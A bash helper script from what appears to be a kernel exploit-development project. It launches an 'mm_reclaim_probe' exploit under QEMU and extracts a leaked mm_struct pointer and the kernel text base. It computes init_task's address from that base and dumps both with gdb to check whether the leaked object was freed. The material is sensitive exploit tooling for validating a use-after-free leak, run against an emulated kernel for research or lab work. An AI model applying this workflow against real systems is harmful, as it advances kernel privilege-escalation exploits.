#!/bin/bash
# Read a KNOWN-LIVE mm_struct (PID 1's) and compare its first field with the
# leaked one.  This is the control that tells us whether "mmap" holding a
# non-pointer value means the object was freed, or whether this kernel simply
# stores something else there at task creation time.
set -u
cd "$(dirname "$0")/../.." || exit 1
NAME=livemm
LOG=work/logs/$NAME.log
rm -f "$LOG"
QEMU_DEBUG=1 bash scripts/run-exploit.sh exploit/build/mm_reclaim_probe "$NAME" 600 \
    0xffffffc000000000,0xffffffc080000000 >work/logs/$NAME.out 2>&1 &
QP=$!
for i in $(seq 1 160); do
    grep -aq "BASELINE" "$LOG" 2>/dev/null && break
    kill -0 $QP 2>/dev/null || break
    sleep 3
done
MM=$(grep -a "MM_LEAKED=" "$LOG" | tail -1 | sed -n 's/.*MM_LEAKED=\(0x[0-9a-f]*\).*/\1/p')
TEXT=$(grep -a "\.text :" "$LOG" | sed -n 's/.*\.text : \(0x[0-9a-f]*\).*/\1/p')
IT=$(python3 -c "print(hex(0xffffff800a3f32c0+(int('$TEXT',16)-0xffffff8008080000)))")
echo "[lm] leaked=$MM init_task=$IT"
cat > /tmp/lm.gdb <<GEOF
set pagination off
set confirm off
target remote :1247
printf "=== init_task (control, if mm non-NULL it is live) ===\n"
x/8gx $IT
printf "\n=== leaked mm ===\n"
x/8gx $MM
detach
quit
GEOF
timeout 180 ./toolchain/aarch64--glibc--stable-2020.02-2/bin/aarch64-linux-gdb -q -batch -x /tmp/lm.gdb 2>&1 | tail -25
kill $QP 2>/dev/null
